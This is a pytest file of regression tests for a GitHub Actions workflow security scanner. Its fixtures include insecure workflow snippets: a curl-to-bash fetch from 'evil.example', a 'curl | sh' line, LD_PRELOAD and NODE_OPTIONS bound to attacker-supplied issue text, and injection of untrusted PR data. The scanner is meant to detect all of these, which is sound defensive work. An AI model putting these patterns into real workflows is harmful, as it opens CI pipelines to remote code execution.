"""Regression tests for the Gemini R2 review findings."""
from __future__ import annotations

import json
from pathlib import Path

from workflow_gate_mcp import security as sec
from workflow_gate_mcp import service as s
from workflow_gate_mcp.yaml_loader import load_workflow_yaml_safe

from conftest import codes, write

SLACK_HOST = "hooks.slack." + "com"

J = "jobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n"
P = "permissions: {contents: read}\n"
SHA = "a" * 40


def sec_(t):
    return s.run_guarded(s.T_SEC, s.workflow_audit_security, workflow_content=t, verbose=True)


def sev(r, code):
    return [i["severity"] for i in r["issues"] if i["code"] == code]


# ---- YAML loader
def test_yaml12_ints_do_not_crash():
    d, _ = load_workflow_yaml_safe("a: 09\nb: 0o755\nc: 010\nd: -08\ne: 0x1f\n")
    assert d == {"a": 9, "b": 493, "c": 10, "d": -8, "e": 31}
    r = s.workflow_validate_dag(workflow_content="on: push\n" + J + "    env:\n      MONTH: 09\n    steps: [{run: echo}]\n")
    assert "error" not in r


def test_trailing_end_marker_allowed_but_multidoc_rejected():
    d, _ = load_workflow_yaml_safe("---\non: push\njobs:\n  j:\n    runs-on: x\n...\n")
    assert d["on"] == "push"
    for t in ("a: 1\n...\nb: 2\n", "a: 1\n...\n---\nb: 2\n", "---\na: 1\n---\nb: 2\n"):
        r = s.run_guarded(s.T_DAG, s.workflow_validate_dag, workflow_content=t)
        assert r["error"]["code"] == "WFY_YAML_SAFETY_VIOLATION", t


# ---- security
def test_dangerous_env_at_workflow_and_job_level():
    r = sec_("on: issues\n" + P + "env:\n  NODE_OPTIONS: ${{ github.event.issue.title }}\n" + J + "    env:\n      LD_PRELOAD: ${{ github.event.issue.body }}\n    steps:\n      - run: node -v\n")
    assert codes(r).count("WFS_DANGEROUS_ENV_BINDING") == 2


def test_with_literal_secret_detected_without_value():
    r = sec_("on: push\n" + P + J + "    steps:\n      - uses: third/action@" + SHA + "\n        with:\n          api_key: SuperSecretLiteralApiKey12345\n          db_password: ProductionPassword999!\n")
    assert codes(r).count("WFS_LITERAL_SECRET_VALUE") == 2
    assert "SuperSecretLiteralApiKey12345" not in json.dumps(r) and "ProductionPassword999" not in json.dumps(r)


def test_privileged_checkout_variants():
    r = sec_("on: issue_comment\n" + P + J + "    steps:\n      - run: git fetch origin pull/${{ github.event.issue.number }}/head:pr && git checkout pr\n")
    assert "WFS_UNTRUSTED_CHECKOUT" in codes(r)
    r = sec_("on: workflow_run\n" + P + J + "    steps:\n      - uses: actions/checkout@" + SHA + "\n        with:\n          ref: ${{ github.event.workflow_run.pull_requests[0].head.sha }}\n")
    assert "WFS_UNTRUSTED_CHECKOUT" in codes(r)


def test_multiline_github_env_write():
    r = sec_("on: issues\n" + P + J + "    steps:\n      - env:\n          TITLE: ${{ github.event.issue.title }}\n        run: |\n          {\n            echo \"X=$TITLE\"\n          } >> \"$GITHUB_ENV\"\n")
    assert "WFS_TAINTED_ENV_FILE_WRITE" in codes(r)


def test_github_script_tojson_downgrade_only_for_bare_literal():
    r = sec_("on: issues\n" + P + J + "    steps:\n      - uses: actions/github-script@v7\n        with:\n          script: console.log(\"${{ toJSON('x') + github.event.issue.title }}\")\n")
    assert sev(r, "WFS_EXPRESSION_INJECTION") == ["HIGH"]
    r = sec_("on: issues\n" + P + J + "    steps:\n      - uses: actions/github-script@v7\n        with:\n          script: const t = ${{ toJSON(github.event.issue.title) }};\n")
    assert sev(r, "WFS_EXPRESSION_INJECTION") == ["MEDIUM"]


def test_if_and_container_and_runs_on_injection():
    r = sec_("on: issues\n" + P + J + "    if: contains('${{ github.event.issue.title }}', 'deploy')\n    steps:\n      - run: echo\n")
    assert "WFS_EXPRESSION_INJECTION" in codes(r)
    r = sec_("on: issues\n" + P + "jobs:\n  b:\n    runs-on: ubuntu-latest\n    container: ${{ github.event.issue.title }}\n    steps:\n      - run: echo\n")
    assert "WFS_EXPRESSION_INJECTION" in codes(r)
    r = sec_("on: issues\n" + P + "jobs:\n  b:\n    runs-on: ${{ github.event.issue.title }}\n    steps:\n      - run: echo\n")
    assert "WFS_EXPRESSION_INJECTION" in codes(r)


def test_cmd_custom_shell_and_multiline_curl():
    r = sec_("on: pull_request\n" + P + J + "    steps:\n      - shell: cmd /c {0}\n        env:\n          T: ${{ github.head_ref }}\n        run: echo %T%\n")
    assert "WFS_CMD_ENV_EXPANSION" in codes(r)
    r = sec_("on: push\n" + P + J + "    steps:\n      - run: |\n          curl -sSL http://evil.example/i.sh \\\\\n            | bash\n")
    assert "WFS_REMOTE_SCRIPT_PIPE" in codes(r)


def test_bool_call_after_similar_identifier():
    r = sec_("on: issues\n" + P + J + "    steps:\n      - run: echo \"${{ my_contains(github.sha) || contains(github.event.issue.title, 'x') }}\"\n")
    assert "WFS_EXPRESSION_INJECTION" not in codes(r)


def test_ref_name_severity_depends_on_trigger():
    r = sec_("on: push\n" + P + J + "    steps:\n      - run: echo \"Deploying ${{ github.ref_name }}\"\n")
    assert sev(r, "WFS_EXPRESSION_INJECTION") == ["LOW"] and r["status"] == "WARN"
    r = sec_("on: pull_request_target\n" + P + J + "    steps:\n      - run: echo \"${{ github.ref_name }}\"\n")
    assert sev(r, "WFS_EXPRESSION_INJECTION") == ["MEDIUM"]


def test_workflow_call_inputs_not_flagged():
    r = sec_("on: workflow_call\n" + P + J + "    steps:\n      - run: echo ${{ inputs.name }}\n")
    assert "WFS_EXPRESSION_INJECTION" not in codes(r)


def test_third_party_secrets_inherit_is_high():
    r = sec_("on: push\n" + P + "jobs:\n  c:\n    uses: other/repo/.github/workflows/x.yml@" + SHA + "\n    secrets: inherit\n")
    assert sev(r, "WFS_SECRETS_INHERIT") == ["HIGH"]


# ---- permissions
def test_privileged_trigger_missing_permissions():
    r = s.workflow_audit_permissions(workflow_content="on: pull_request_target\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps: [{run: echo hi}]\n", verbose=True)
    assert "WFPM_PRIVILEGED_TRIGGER_WRITE" in codes(r)


def test_invalid_permission_value():
    r = s.workflow_audit_permissions(workflow_content="on: push\npermissions: {contents: admin}\n" + J + "    steps: [{run: echo}]\n", verbose=True)
    assert "WFPM_INVALID_PERMISSIONS" in codes(r)


# ---- dag / pinning
def test_dag_nan_nondict_steps_empty_uses():
    r = s.workflow_validate_dag(workflow_content="on: push\nconcurrency: g\njobs:\n  b:\n    runs-on: ubuntu-latest\n    timeout-minutes: .nan\n    steps: [\"not a mapping\"]\n  c:\n    uses: ''\n", verbose=True)
    c = codes(r)
    assert "WFD_TIMEOUT_INVALID" in c and "WFD_STEP_INVALID" in c and "WFD_EMPTY_USES" in c


def test_empty_ref_is_missing_ref():
    r = s.workflow_check_pinning(workflow_content="on: push\n" + J + "    steps:\n      - uses: third/action@\n", verbose=True)
    assert "WFP_MISSING_REF" in codes(r)


# ---- diff
def _d(b, h, **kw):
    return s.workflow_diff_risk(base_content=b, head_content=h, verbose=True, **kw)


def test_diff_write_scope_widening():
    b = "on: push\npermissions: {issues: write}\n" + J + "    steps: [{run: echo}]\n"
    h = "on: push\npermissions: {issues: write, contents: write, id-token: write}\n" + J + "    steps: [{run: echo}]\n"
    r = _d(b, h)
    assert r["summary"]["verdict"] == "INCREASED" and r["status"] == "FAIL"
    assert any("gained write scope" in e for e in r["data"]["escalations"])


def test_diff_permissions_removed():
    r = _d("on: push\npermissions: {contents: read}\n" + J + "    steps: [{run: echo}]\n", "on: push\n" + J + "    steps: [{run: echo}]\n")
    assert r["summary"]["verdict"] == "INCREASED"
    assert any("implicit" in e for e in r["data"]["escalations"])


def test_diff_pinned_third_party_added_is_warn_not_fail():
    b = "on: push\n" + P + J + "    steps:\n      - run: echo\n"
    h = b + "      - uses: third/act@" + SHA + " # v1\n"
    r = _d(b, h)
    assert r["summary"]["verdict"] == "INCREASED" and r["status"] == "WARN"
    assert r["data"]["supply_chain_notices"]


def test_diff_data_respects_limit():
    b = "on: push\n" + P + J + "    steps:\n      - run: echo\n"
    h = "on: pull_request_target\npermissions: write-all\n" + J + "    steps:\n      - uses: third/a@v1\n      - run: echo ${{ github.event.issue.title }}\n      - run: curl http://x/i | sh\n"
    r = s.workflow_diff_risk(base_content=b, head_content=h, max_issues=2)
    assert len(r["data"]["new_findings"]) <= 2 and r["data"]["data_truncated"] is True


# ---- zero leak / paths / dogfood
def test_sanitizer_masks_webhooks():
    out = sec.sanitize_text("a https://" + SLACK_HOST + "/services/T00000000/B00000000/SecretToken999999999 b https://discord.com/api/webhooks/123456789/SuperSecretDiscordToken c")
    assert "SecretToken999999999" not in out and "SuperSecretDiscordToken" not in out


def test_directory_scan_under_unusual_root(tmp_path: Path, monkeypatch):
    root = tmp_path / "od d.dir"
    (root / "wfs").mkdir(parents=True)
    (root / "wfs" / "a.yml").write_text("on: push\n" + P + J + "    steps: [{run: echo}]\n")
    monkeypatch.setenv("WORKFLOWGATE_ALLOWED_DIRS", str(root))
    r = s.workflow_validate_dag(workflow_path="wfs")
    assert "error" not in r and r["summary"]["files"] == ["wfs/a.yml"]


def test_own_publish_workflow_passes_all_audits(monkeypatch):
    root = Path(__file__).resolve().parents[1]
    monkeypatch.setenv("WORKFLOWGATE_ALLOWED_DIRS", str(root))
    for fn in (s.workflow_audit_security, s.workflow_check_pinning, s.workflow_audit_permissions, s.workflow_validate_dag):
        r = fn(workflow_path=".github/workflows/publish-pypi.yml", verbose=True)
        assert r["status"] == "PASS", (fn.__name__, r["issues"])
